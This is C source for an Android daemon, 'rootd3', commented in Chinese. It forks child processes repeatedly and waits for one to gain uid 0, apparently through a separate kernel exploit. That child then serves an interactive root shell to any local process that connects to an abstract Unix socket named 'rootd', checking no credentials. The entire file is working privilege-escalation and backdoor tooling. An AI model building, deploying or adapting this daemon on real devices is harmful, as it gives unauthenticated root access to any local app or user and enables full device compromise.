/* rootd3 — 选举协议版 daemon
 * 父进程每 300ms fork 一个子进程；子进程每 200ms 调 getuid()
 * 看到 uid==0 的成为赢家（记录日志并服务连接）；其余 20 秒后退出。
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdarg.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <signal.h>
#include <stddef.h>
#include <sys/socket.h>
#include <sys/un.h>
#include <sys/wait.h>
#include <sys/stat.h>
#include <sys/time.h>
#include <time.h>

#define LOGF "/data/local/tmp/rootd.log"
static void lg(const char *fmt, ...) {
    va_list ap; va_start(ap, fmt);
    int fd = open(LOGF, O_WRONLY|O_CREAT|O_APPEND, 0644);
    if (fd >= 0) { vdprintf(fd, fmt, ap); close(fd); }
    va_end(ap);
}
static void serve(int ls, const char *shell) {
    for (;;) {
        struct timeval tv = {1, 0};
        fd_set rf; FD_ZERO(&rf); FD_SET(ls, &rf);
        int r = select(ls+1, &rf, NULL, NULL, &tv);
        if (r <= 0) continue;
        int c = accept(ls, NULL, NULL);
        if (c < 0) continue;
        struct ucred cr; socklen_t cl = sizeof cr;
        memset(&cr, 0, sizeof cr);
        getsockopt(c, SOL_SOCKET, SO_PEERCRED, &cr, &cl);
        lg("WINNER-ACCEPT pid=%d peer=%d peeruid=%d uid=%d euid=%d\n",
           (int)getpid(), (int)cr.pid, (int)cr.uid, (int)getuid(), (int)geteuid());
        pid_t p = fork();
        if (p == 0) {
            dup2(c, 0); dup2(c, 1); dup2(c, 2);
            if (c > 2) close(c);
            setresgid(0,0,0); setresuid(0,0,0);
            execl(shell, shell, "-i", (char *)NULL);
            _exit(127);
        }
        close(c);
    }
}
static void child(int ls, const char *shell) {
    time_t end = time(NULL) + 20;
    while (time(NULL) < end) {
        if (getuid() == 0 || geteuid() == 0) {
            lg("WINNER pid=%d uid=%d euid=%d\n", (int)getpid(), (int)getuid(), (int)geteuid());
            serve(ls, shell);         /* 赢家一直服务 */
            return;
        }
        struct timeval tv = {0, 200000};
        fd_set rf; FD_ZERO(&rf); FD_SET(ls, &rf);
        int r = select(ls+1, &rf, NULL, NULL, &tv);
        if (r > 0) {
            int c = accept(ls, NULL, NULL);
            if (c < 0) continue;
            struct ucred cr; socklen_t cl = sizeof cr;
            memset(&cr, 0, sizeof cr);
            getsockopt(c, SOL_SOCKET, SO_PEERCRED, &cr, &cl);
            lg("ACCEPT pid=%d peer=%d peeruid=%d myuid=%d myeuid=%d\n",
               (int)getpid(), (int)cr.pid, (int)cr.uid, (int)getuid(), (int)geteuid());
            pid_t p = fork();
            if (p == 0) {
                dup2(c, 0); dup2(c, 1); dup2(c, 2);
                if (c > 2) close(c);
                setresgid(0,0,0); setresuid(0,0,0);
                execl(shell, shell, "-i", (char *)NULL);
                _exit(127);
            }
            close(c);
        }
    }
    _exit(0);
}
int main(int argc, char **argv) {
    const char *shell = (argc > 1) ? argv[1] : "/system/bin/sh";
    signal(SIGCHLD, SIG_IGN);
    int s = socket(AF_UNIX, SOCK_STREAM, 0);
    if (s < 0) { lg("socket: %d\n", errno); return 1; }
    struct sockaddr_un sa; memset(&sa, 0, sizeof sa);
    sa.sun_family = AF_UNIX;
    sa.sun_path[0] = 0;
    strncpy(sa.sun_path + 1, "rootd", sizeof(sa.sun_path) - 2);
    socklen_t salen = (socklen_t)(offsetof(struct sockaddr_un, sun_path) + 1 + 5);
    if (bind(s, (struct sockaddr *)&sa, salen) < 0) { lg("bind: %d\n", errno); return 1; }
    if (listen(s, 32) < 0) { lg("listen: %d\n", errno); return 1; }
    lg("rootd3 up pid=%d uid=%d (fork every 300ms, election)\n", (int)getpid(), (int)getuid());
    for (;;) {
        pid_t p = fork();
        if (p == 0) { child(s, shell); _exit(0); }
        usleep(300000);
    }
}
